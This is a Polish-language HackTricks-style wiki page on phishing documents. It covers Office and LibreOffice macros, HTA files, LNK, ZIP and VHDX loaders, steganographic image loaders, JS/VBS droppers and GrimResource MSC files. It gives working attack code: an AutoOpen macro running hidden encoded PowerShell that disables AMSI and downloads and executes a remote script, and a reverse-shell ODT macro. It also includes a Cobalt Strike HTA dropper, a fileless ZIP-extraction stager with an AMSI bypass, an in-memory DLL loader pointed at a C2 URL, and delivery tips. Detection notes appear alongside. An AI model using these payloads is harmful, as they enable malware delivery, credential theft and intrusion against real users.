# <span class="translation-source-anchor" id="phishing-files--documents"></span>Pliki i dokumenty phishingowe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Dokumenty pakietu Office

Microsoft Word przeprowadza walidację danych pliku przed jego otwarciem. Walidacja danych polega na identyfikacji struktury danych zgodnie ze standardem OfficeOpenXML. Jeśli podczas identyfikacji struktury danych wystąpi błąd, analizowany plik nie zostanie otwarty.

Zazwyczaj pliki programu Word zawierające makra mają rozszerzenie `.docm`. Można jednak zmienić rozszerzenie pliku, zachowując możliwość wykonywania zawartych w nim makr.\
Na przykład pliki RTF nie obsługują makr, ale plik DOCM ze zmienionym rozszerzeniem na RTF zostanie obsłużony przez program Microsoft Word i będzie mógł wykonywać makra.\
Te same mechanizmy i zasady działania dotyczą wszystkich programów pakietu Microsoft Office (Excel, PowerPoint itd.).

Za pomocą poniższego polecenia można sprawdzić, które rozszerzenia będą obsługiwane przez niektóre programy pakietu Office:

```bash
assoc | findstr /i "word excel powerp"
```

Pliki DOCX odwołujące się do zdalnego szablonu (Plik – Opcje – Dodatki – Zarządzaj: Szablony – Przejdź), który zawiera makra, również mogą je „wykonywać”.

### <span class="translation-source-anchor" id="external-image-load"></span>Ładowanie zewnętrznego obrazu

Przejdź do: _Wstawianie --> Szybkie części --> Pole_\
_**Kategorie**: Łącza i odwołania, **Nazwy pól**: includePicture, oraz **Nazwa pliku lub adres URL**:_ http://<ip>/whatever

![Dokumenty pakietu Office — ładowanie zewnętrznego obrazu: przejdź do: Wstawianie -- Szybkie części -- Pole](<../../images/image (155).png>)

Informacje o analizie otrzymanego dokumentu, a nie tworzeniu go, znajdziesz w artykule [Analiza makr VBA: bezużyteczny kod i formularze UserForms](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms).

### <span class="translation-source-anchor" id="macros-backdoor"></span>Makro jako backdoor

Za pomocą makr można uruchamiać dowolny kod z dokumentu.

#### <span class="translation-source-anchor" id="autoload-functions"></span>Funkcje automatycznego uruchamiania

Im częściej są używane, tym większe prawdopodobieństwo, że wykryje je program antywirusowy.

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>Przykłady kodu makr

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>Excel `Workbook_Open` z fragmentami ładunku w komórkach

Makro `.xlsm` może przechowywać zakodowany plik wykonywalny w komórkach arkusza, zamiast w kodzie źródłowym VBA. W opisywanym przykładzie `Workbook_Open` wywołuje procedurę, która łączy ciąg Base64 z komórek począwszy od `Sheets("Sheet 1").Range("D11")`, aż do napotkania pustej komórki, dekoduje go, zapisuje w lokalizacji `%ProgramData%` i uruchamia. Makro musi być włączone lub dopuszczone do automatycznego uruchamiania; fragment pokazuje jedynie odtwarzanie zawartości komórek, a nie funkcje pomocnicze do dekodowania i zapisywania pliku.<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

Zgłoszona procedura zapisuje i uruchamia plik tylko wtedy, gdy `Dir(payload) = ""`. Jeśli ta ścieżka już istnieje, przy kolejnych otwarciach pomija obie czynności.<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>Ręczne usuwanie metadanych

Przejdź do **Plik > Informacje > Inspekcja dokumentu > Inspekcja dokumentu**, aby otworzyć Inspektora dokumentów. Kliknij **Inspekcja** , a następnie **Usuń wszystko** obok sekcji **Właściwości dokumentu i informacje osobiste**.

#### <span class="translation-source-anchor" id="doc-extension"></span>Rozszerzenie DOC

Po zakończeniu wybierz z listy rozwijanej **Zapisz jako typ** i zmień format z **`.docx`** na **Word 97–2003 `.doc`**.\
Zrób to, ponieważ **`.docx` nie pozwala zapisywać makr** , a rozszerzenie obsługujące makra **`.docm`** ma **złą reputację** **wśród użytkowników** (np. ikona miniatury zawiera ogromny znak `!`, a niektóre bramki pocztowe lub internetowe całkowicie je blokują). Dlatego **starsze rozszerzenie `.doc` to najlepszy kompromis**.

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>Generatory złośliwych makr

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Generator makr Mythic**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>Makra automatycznie uruchamiane w dokumentach LibreOffice ODT (Basic)

Dokumenty LibreOffice Writer mogą zawierać makra Basic i automatycznie je uruchamiać po otwarciu pliku, przypisując makro do zdarzenia **Otwórz dokument** (Narzędzia → Dostosuj → Zdarzenia → Otwórz dokument → Makro…).<sup>[[1]](#references)</sup> Proste makro otwierające powłokę zwrotną wygląda tak:

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

Zwróć uwagę na podwójne cudzysłowy (`""`) w ciągu znaków — LibreOffice Basic używa ich do ucieczki dosłownych cudzysłowów, dlatego ładunki kończące się na `...==""")` zachowują poprawne zrównoważenie zarówno polecenia wewnętrznego, jak i argumentu Shell.

Wskazówki dotyczące dostarczania:

- Zapisz plik jako `.odt` i przypisz makro do zdarzenia dokumentu, aby uruchamiało się natychmiast po jego otwarciu.
- Wysyłając wiadomość e-mail za pomocą `swaks`, użyj `--attach @resume.odt` (znak `@` jest wymagany, aby jako załącznik wysłana została zawartość pliku, a nie ciąg znaków z jego nazwą). Ma to kluczowe znaczenie przy nadużywaniu serwerów SMTP, które akceptują dowolnych odbiorców `RCPT TO` bez weryfikacji.

## <span class="translation-source-anchor" id="hta-files"></span>Pliki HTA

HTA to program Windows, który **łączy HTML z językami skryptowymi (takimi jak VBScript i JScript)**. Tworzy interfejs użytkownika i działa jako aplikacja „w pełni zaufana”, bez ograniczeń wynikających z modelu bezpieczeństwa przeglądarki.

HTA uruchamia się za pomocą **`mshta.exe`**, który jest zazwyczaj **instalowany** razem z **Internet Explorerem**, co oznacza, że **`mshta` zależy od IE**. Jeśli więc program został odinstalowany, pliki HTA nie będą mogły się uruchomić.

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>Fałszywe karty załączników w wiadomościach HTML

Wiadomość e-mail w formacie HTML może naśladować natywną kartę podglądu załącznika dostawcy poczty, zamiast zawierać prawdziwy załącznik. Talos zaobserwował kartę Gmaila odtworzoną z czterech części MIME z obrazami PNG osadzonymi w wiadomości i zakodowanymi w Base64. Cały element wizualny był objęty jednym odnośnikiem, a wartość odbiorcy w `?m=<target-id>` umożliwiała śledzenie poszczególnych odbiorców. Odnośnik zaczynał się od `//`, a nie od `http://` ani `https://`; przeglądarki obsługują ten format względny względem protokołu, ale narzędzia do wyodrębniania adresów URL, które rozpoznają tylko w pełni kwalifikowane adresy URL, mogą go przeoczyć.<sup>[[11]](#references)</sup>

Podczas analizy sprawdź surową wiadomość MIME, zamiast ufać wyrenderowanej liście załączników. Odtwórz sposób, w jaki osadzone części obrazu składają się na wizualną kartę, znajdź obejmujący ją odnośnik i znormalizuj wartości `href` względne względem protokołu przed wyodrębnieniem adresów URL.<sup>[[11]](#references)</sup>

Informacje o fałszowaniu nadawcy w kopercie/nagłówku i testowaniu zgodności DMARC znajdziesz w artykule [Środki zaradcze przeciwko fałszowaniu poczty SMTP](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender).

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>Wymuszanie uwierzytelniania NTLM

Istnieje kilka sposobów, aby **zdalnie wymusić uwierzytelnianie NTLM**, na przykład można dodać **niewidoczne obrazy** do wiadomości e-mail lub kodu HTML, do którego użytkownik uzyska dostęp (nawet atak MitM przez HTTP?). Można też wysłać ofierze **adres plików** , które **wywołają** **uwierzytelnienie** już przy **otwieraniu folderu.**

**Więcej pomysłów znajdziesz na następujących stronach:**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Przekaźnik NTLM

Pamiętaj, że możesz nie tylko wykraść skrót lub dane uwierzytelniające, ale także **przeprowadzać ataki przekaźnikowe NTLM**:

- [**Ataki przekaźnikowe NTLM**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8 (przekaźnik NTLM do certyfikatów)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>Skrót LNK do lokalnego etapowania poleceń za pomocą `ftp.exe`

Skrót może uruchomić `ftp.exe -s:icon.ico` z tekstowym plikiem poleceń ukrytym pod rozszerzeniem obrazu.<sup>[[12]](#references)</sup> Opcja `-s:` odczytuje lokalne polecenia FTP; w systemie Windows 8 i nowszych wersjach plik musi być zakodowany w UTF-8.<sup>[[13]](#references)</sup> Wiersz zaczynający się od `!` uruchamia lokalne polecenie za pośrednictwem `cmd /c`, nie wysyłając go do serwera FTP. Do tej lokalnej ścieżki wykonania nie jest wymagane połączenie FTP.<sup>[[14]](#references)</sup> W opisanym łańcuchu skrypt FTP odwoływał się do drugiego pliku poleceń. Liczy się cały wiersz `!`: samo `!more res.ico` wyświetla plik, natomiast potok przekazany do `cmd` wykonuje jego zawartość.<sup>[[12]](#references)[[14]](#references)</sup>

W tym samym łańcuchu użyto cyklicznego zadania, które ponownie odczytywało zapisywalny plik poleceń, zamiast instalować nowy plik wykonywalny przy każdej aktualizacji. Akcja zadania to `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd`; plik zawierał polecenie pobierające instrukcje podczas uruchomienia. W pokrewnym wariancie przed zaplanowanym uruchomieniem pobierano zastępczy plik poleceń. Plik musi istnieć i być czytelny w chwili uruchomienia zadania; `conhost` nie podnosi uprawnień zadania ponad skonfigurowany token użytkownika.<sup>[[12]](#references)</sup> Informacje o działaniu zadań znajdziesz w sekcji [wykonywanie zadań zaplanowanych](../../windows-hardening/lateral-movement/atexec.md).

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>Skrót VHDX z ukrytym MSI i dokumentem-przynętą

Zamontowany plik VHDX może wyświetlać widoczny skrót LNK, ukrywając jednocześnie w tym samym woluminie plik MSI i arkusz kalkulacyjny-przynętę. W opisanym łańcuchu skrót LNK używał `cmd.exe /c Visa_Details.msi & Attachment-2.xls`. Separator `&` otwiera dokument-przynętę nawet wtedy, gdy polecenie instalatora zakończy się niepowodzeniem; otwarcie dokumentu nie dowodzi, że instalacja się powiodła. To wariant dostarczenia opisany w sekcji [wykonywanie niestandardowej akcji MSI](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md), a nie samodzielna eskalacja uprawnień przez MSI.<sup>[[12]](#references)</sup>

W przypadku tego MSI wartość `CustomAction.Type` **194** łączy plik EXE przechowywany w tabeli `Binary` (**2**) z flagami ignorowania kodu zwrotnego (**64**) i wykonywania asynchronicznego (**128**). Połączenie **64 + 128** oznacza, że Instalator Windows nie czeka na zakończenie działania pliku EXE; sama flaga 128 powodowałaby oczekiwanie do końca sekwencji.<sup>[[15]](#references)[[16]](#references)</sup> Przed przypisaniem wykonania temu osadzonemu plikowi EXE sprawdź wartość `Source` akcji w tabeli `Binary` oraz jej położenie w `InstallExecuteSequence`. Przypisaniem wykonania temu osadzonemu plikowi EXE.<sup>[[12]](#references)[[15]](#references)</sup> [Zdalny plik MSI można dostarczyć za pośrednictwem ścieżki UNC WebDAV](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path), ale jest to inny punkt wejścia.

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>Programy ładujące LNK + ładunki osadzone w ZIP-ach (bezplikowy łańcuch infekcji)

Wysoce skuteczne kampanie dostarczają archiwum ZIP zawierające dwa legalne dokumenty-przynęty (PDF/DOCX) oraz złośliwy plik .lnk. Sztuczka polega na tym, że właściwy program ładujący PowerShell jest zapisany w surowych bajtach ZIP-a za unikatowym znacznikiem, a plik .lnk wyodrębnia go i uruchamia w całości w pamięci.<sup>[[2]](#references)</sup>

Typowy przebieg działania zaimplementowany jako jednolinijkowy skrypt PowerShell w pliku .lnk:

1) Znajduje oryginalny plik ZIP w typowych lokalizacjach: na pulpicie, w folderach Pobrane i Dokumenty, w %TEMP%, %ProgramData% oraz w katalogu nadrzędnym bieżącego katalogu roboczego.
2) Odczytuje bajty ZIP-a i wyszukuje zakodowany na stałe znacznik (np. xFIQCV). Wszystko, co znajduje się za znacznikiem, stanowi osadzony ładunek PowerShell.
3) Kopiuje plik ZIP do %ProgramData%, rozpakowuje go w tym miejscu i otwiera dokument-przynętę .docx, aby uwiarygodnić działanie.
4) Obejście AMSI dla bieżącego procesu: `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) Deobfuskowuje kolejny etap (np. usuwa wszystkie znaki #) i uruchamia go w pamięci.

Przykładowy szkielet skryptu PowerShell do wyodrębniania i uruchamiania osadzonego etapu:

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

Uwagi
- Do dostarczania ładunku często wykorzystuje się subdomeny renomowanych usług PaaS (np. *.herokuapp.com), a dostęp do ładunków może być warunkowany (np. serwowanie nieszkodliwych plików ZIP zależnie od adresu IP lub nagłówka UA).
- Kolejny etap często odszyfrowuje kod powłoki zakodowany w base64 lub XOR i uruchamia go za pomocą Reflection.Emit + VirtualAlloc, aby ograniczyć ślady na dysku.

Mechanizm utrwalania stosowany w tym samym łańcuchu infekcji
- Przejęcie biblioteki typów COM kontrolki Microsoft Web Browser sprawia, że IE/Explorer lub dowolna aplikacja, która ją osadza, automatycznie ponownie uruchamia ładunek.<sup>[[2]](#references)[[4]](#references)</sup> Szczegóły i gotowe polecenia znajdziesz tutaj:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- Pliki ZIP zawierające ciąg ASCII pełniący funkcję znacznika (np. xFIQCV), dołączony na końcu danych archiwum.
- Plik .lnk, który przeszukuje katalogi nadrzędne i foldery użytkownika w poszukiwaniu pliku ZIP, a następnie otwiera dokument-przynętę.
- Manipulowanie AMSI za pomocą `[System.Management.Automation.AmsiUtils]::amsiInitFailed`.
- Długie wątki korespondencji biznesowej zakończone linkami w domenach zaufanych usług PaaS.

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>Najpierw przynęta w pliku LNK → utrwalanie przez zaplanowane zadanie → sideloading zaufanego pliku CPL

Innym powtarzającym się schematem jest **plik `.lnk` podszywający się pod dokument** , który natychmiast otwiera nieszkodliwy dokument-przynętę, jednocześnie przygotowując w tle właściwy łańcuch infekcji.<sup>[[3]](#references)</sup>

Zaobserwowany przebieg działania:
1. Skrót **podszywa się pod plik PDF** i używa `conhost.exe` lub podobnego procesu pośredniczącego do uruchomienia zaciemnionego programu pobierającego napisanego w PowerShellu.
2. Skrypt PowerShell dzieli oczywiste tokeny (`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`), aby proste mechanizmy wykrywania szukające ciągów `iwr`, `gci`, `ren`, `cpi` lub `schtasks` nie rozpoznały polecenia.
3. Program inicjujący najpierw pobiera **dokument-przynętę**, otwiera go przed ofiarą, a następnie odtwarza złośliwe pliki w tle.
4. Ładunki mogą być zapisywane z **nietypowymi rozszerzeniami** , a następnie zmieniać nazwę przez usunięcie znaków wypełniających, co opóźnia pojawienie się oczywistych artefaktów `.exe` / `.cpl`.
5. Trwałość zapewnia **zaplanowane zadanie uruchamiane co minutę** , które uruchamia zaufany plik binarny hosta ze ścieżki, w której użytkownik może zapisywać pliki.

Podstawowe wskazówki do wykrywania tego wzorca:

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

Warto zwrócić uwagę na następujący układ plików pośrednich:
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` lub `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>Dlaczego drugi etap jest trudny do wykrycia

W analizie przypadku Rapid7 zaplanowane zadanie wielokrotnie uruchamiało **`Fondue.exe`** z lokalizacji `C:\Users\Public\`. Ponieważ plik **`APPWIZ.cpl`** umieszczono obok niego, a eksportował funkcję **`RunFODW`**, zaufany plik binarny firmy Microsoft ładował bocznie złośliwy plik CPL zamiast legalnej kopii systemowej.

Następnie plik CPL:
- Odczytuje zaszyfrowany blok **AES-256-CBC** z lokalizacji `C:\Windows\Tasks\editor.dat`
- Odszyfrowuje go za pomocą **Windows CNG / `bcrypt.dll`**
- Przydziela pamięć wykonywalną i kopiuje do niej odszyfrowany kod powłoki
- Uruchamia go pośrednio, przekazując wskaźnik do kodu powłoki jako funkcję zwrotną dla **`EnumUILanguagesW`**

Ten ostatni krok warto wykrywać osobno: złośliwe oprogramowanie często unika bezpośredniego skoku `((void(*)())buf)()`, a zamiast tego nadużywa **legalnego WinAPI przyjmującego funkcję zwrotną** , aby przekazać sterowanie.

Odszyfrowanym ładunkiem w tej kampanii był kod powłoki **Donut** , który następnie w całości mapował końcowy plik PE w pamięci oraz modyfikował **AMSI/WLDP/ETW** w bieżącym procesie, zanim przekazał mu sterowanie. Więcej informacji o ładowaniu bocznym i przetwarzaniu końcowym w pamięci można znaleźć tutaj:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

Praktyczne punkty wyjścia do wykrywania:
- Plik `.lnk` uruchamiający `powershell.exe` lub `conhost.exe`, po czym pojawia się widoczny dokument-wabik.
- Krótkotrwałe pobieranie plików do **`C:\Users\Public\`** , po którym natychmiast zmieniają one nazwy złożone z nonsensownych rozszerzeń.
- Zaplanowane zadania o mało wyróżniających się nazwach, takich jak `GoogleErrorReport`, uruchamiane z **katalogów, w których użytkownik może zapisywać pliki**.
- Zaufane pliki binarne ładujące pliki **`.cpl` / `.dll`** z tego samego katalogu spoza lokalizacji systemowych.
- Bloki tekstu Base64 zapisywane w **`C:\Windows\Tasks\`** , a następnie odczytywane przez moduł załadowany bocznie.

Informacje o bezpośrednim zdalnym ładowaniu apletów zamiast ich lokalnego ładowania bocznego do CPL znajdziesz w artykule [Aplety Panelu sterowania przez WebDAV](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav).

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>Ładunki ukryte w obrazach i wyodrębniane na podstawie znaczników steganograficznych (skrypt inicjujący PowerShell)

Najnowsze łańcuchy ładowania dostarczają zaciemniony kod JavaScript/VBS, który dekoduje i uruchamia skrypt inicjujący PowerShell zakodowany w Base64. Ten skrypt pobiera obraz (często GIF) zawierający bibliotekę DLL .NET zakodowaną w Base64 i ukrytą jako zwykły tekst między unikatowymi znacznikami początku i końca. Skrypt wyszukuje te delimitery (przykłady spotykane w praktyce: «<<sudo_png>> … <<sudo_odt>>>»), wyodrębnia tekst znajdujący się między nimi, dekoduje go z Base64 do bajtów, ładuje zestaw w pamięci i wywołuje znaną metodę wejściową, przekazując adres URL C2.<sup>[[5]](#references)</sup>

Przebieg działania
- Etap 1: Archiwalny dropper JS/VBS → dekoduje osadzony ciąg Base64 → uruchamia skrypt PowerShell przygotowujący kolejny etap z parametrami -nop -w hidden -ep bypass.
- Etap 2: Skrypt PowerShell przygotowujący kolejny etap → pobiera obraz, wyodrębnia ciąg Base64 ograniczony znacznikami, ładuje bibliotekę DLL .NET w pamięci i wywołuje jej metodę (np. VAI), przekazując adres URL C2 i opcje.
- Etap 3: Loader pobiera końcowy ładunek i zazwyczaj wstrzykuje go metodą process hollowing do zaufanego pliku binarnego (najczęściej MSBuild.exe).<sup>[[7]](#references)[[8]](#references)</sup> Więcej informacji o process hollowing i wykonywaniu kodu za pośrednictwem zaufanych narzędzi znajdziesz tutaj:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

Przykład skryptu PowerShell wyodrębniającego bibliotekę DLL z obrazu i wywołującego metodę .NET w pamięci:

<details>
<summary>Ekstraktor i loader ładunku steganograficznego PowerShell</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

Uwagi
- Jest to technika ATT&CK T1027.003 (steganografia/ukrywanie znaczników).<sup>[[6]](#references)</sup> Znaczniki różnią się między kampaniami.
- Obejście AMSI/ETW i deobfuskacja ciągów znaków są często stosowane przed załadowaniem zestawu.
- Wyszukiwanie zagrożeń: skanuj pobrane obrazy w poszukiwaniu znanych delimiterów; identyfikuj przypadki, gdy PowerShell uzyskuje dostęp do obrazów i natychmiast dekoduje bloki danych Base64.

Zobacz także narzędzia steganograficzne i techniki wyodrębniania danych:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>Droppery JS/VBS → etapowanie PowerShell przez Base64

Powtarzającym się etapem początkowym jest mały, silnie zaciemniony plik `.js` lub `.vbs` dostarczony w archiwum. Jego jedynym celem jest zdekodowanie osadzonego ciągu Base64 i uruchomienie PowerShell z parametrami `-nop -w hidden -ep bypass`, aby zainicjować pobranie kolejnego etapu przez HTTPS.<sup>[[5]](#references)</sup>

Schemat działania (w uproszczeniu):
- Odczytaj zawartość własnego pliku
- Znajdź blok Base64 między ciągami śmieciowymi
- Zdekoduj do skryptu PowerShell w kodowaniu ASCII
- Uruchom za pomocą `wscript.exe`/`cscript.exe`, wywołując `powershell.exe`

Wskazówki pomocne w wyszukiwaniu
- Archiwalne załączniki JS/VBS uruchamiające `powershell.exe` z `-enc`/`FromBase64String` w wierszu poleceń.
- `wscript.exe` uruchamiający `powershell.exe -nop -w hidden` ze ścieżek tymczasowych użytkownika.

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>Dokumenty MSC jako kontenery wykonawcze (GrimResource)

Pliki Microsoft Management Console (`.msc`) to definicje konsoli w formacie XML, zwykle otwierane przez `mmc.exe`. **GrimResource** wykorzystuje odwołanie `StringTable` do zasobu `apds.dll` zawierającego dawny mechanizm XSS, dzięki czemu po otwarciu spreparowanej konsoli przez użytkownika kod JavaScript uruchamia się wewnątrz `mmc.exe`. Zaobserwowane próbki łączyły zaciemnianie oparte na `transformNode` z **DotNetToJScript** , aby uruchomić ładunek .NET bez typowej ścieżki przez makra pakietu Office.<sup>[[9]](#references)</sup>

Podczas wstępnej analizy statycznej traktuj niezaufany plik MSC jak tekst i **nie** klikaj go dwukrotnie:<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

Ważne sygnały behawioralne to ładowanie przez `mmc.exe` środowiska CLR lub składników skryptowych, nawiązywanie połączeń sieciowych albo uruchamianie procesów `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe` lub nieoczekiwanego pliku wykonywalnego. Ten format jest legalny, dlatego wykrywanie powinno korelować **pochodzenie + podejrzaną zawartość XML/skryptu + zachowanie `mmc.exe`** , zamiast blokować wszystkie pliki MSC.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>Przekierowania i kontrolowanie dostarczania ładunku za pomocą plików PDF i kodów QR

